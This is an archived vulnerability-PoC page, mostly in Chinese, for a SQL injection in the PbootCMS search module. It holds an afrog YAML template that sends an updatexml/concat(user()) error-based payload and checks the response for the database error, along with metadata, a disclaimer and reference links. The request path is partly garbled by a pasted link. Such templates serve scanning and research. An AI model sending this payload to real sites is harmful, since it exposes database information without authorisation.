---
title: 'pbootcms-search-sql-injection: PbootCMS search SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: pbootcms
product: PbootCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/pbootcms-search-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/bEYKXixcG5MZrsB9cT45QstyxVIQnAAemQZbbPa6yJwkoUVC5iN3kDTwZQR6KPxcWTX4N130C-d8Jqhz9e2ySuqMAVf7DyEewa3I9Nu7WslP
references:
- https://peiqi.wgpsec.org/wiki/cms/PbootCMS/PbootCMS%20search%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/PbootCMS/PbootCMS%E6%8E%A5%E5%8F%A3entrance.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/PbootCMS/%EF%BC%88CVE-2018-16357%EF%BC%89PbootCMS%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/m0_65150886/article/details/135356797
- https://www.modb.pro/db/120387
- https://github.com/advisories/GHSA-hxqf-qrp4-9h3r
- https://vuldb.com/vuln/313236
- https://nvd.nist.gov/vuln/detail/CVE-2021-28245
- https://github.com/Pbootcms/Pbootcms/issues/3
- https://stack.chaitin.com/poc/detail/375
---

# pbootcms-search-sql-injection: PbootCMS search SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bEYKXixcG5MZrsB9cT45QstyxVIQnAAemQZbbPa6yJwkoUVC5iN3kDTwZQR6KPxcWTX4N130C-d8Jqhz9e2ySuqMAVf7DyEewa3I9Nu7WslP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PbootCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PbootCMS 搜索模块存在SQL注入漏洞。通过漏洞可获取数据库敏感信息。漏洞影响:PbootCMS < 1.2.1 app="PBOOTCMS"

## PoC

```yaml
id: pbootcms-search-sql-injection

info:
  name: PbootCMS search SQL注入漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    PbootCMS 搜索模块存在SQL注入漏洞。通过漏洞可获取数据库敏感信息。漏洞影响:PbootCMS < 1.2.1  app="PBOOTCMS"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/PbootCMS%20search%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: pbootcms,pboot,sqli
  create: 2023/06/15

rules:
  r0:
    request:
      method: GET
      path: /index.php/Search/index?keyword=123&updatexml(1,concat(0x7e,user(),0x7e),1));%23=123](http://127.0.0.1/PbootCMS/index.php/Search/index?keyword=123&updatexml(1,concat(0x7e,user(),0x7e),1));%23=123)
    expression: response.status == 200 && response.body.bcontains(b'XPATH syntax error') && response.body.bcontains(b'执行SQL发生错误')
expression: r0()
```

独立文件：[`pocs/2025/2025_pbootcms-search-sql-injection-pbootcms-search-sql注入漏洞.yaml`](../../pocs/2025/2025_pbootcms-search-sql-injection-pbootcms-search-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/pbootcms-search-sql-injection.yaml
- https://peiqi.wgpsec.org/wiki/cms/PbootCMS/PbootCMS%20search%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/PbootCMS/PbootCMS%E6%8E%A5%E5%8F%A3entrance.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/PbootCMS/%EF%BC%88CVE-2018-16357%EF%BC%89PbootCMS%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/m0_65150886/article/details/135356797
- https://www.modb.pro/db/120387
- https://github.com/advisories/GHSA-hxqf-qrp4-9h3r
- https://vuldb.com/vuln/313236
- https://nvd.nist.gov/vuln/detail/CVE-2021-28245
- https://github.com/Pbootcms/Pbootcms/issues/3
- https://stack.chaitin.com/poc/detail/375
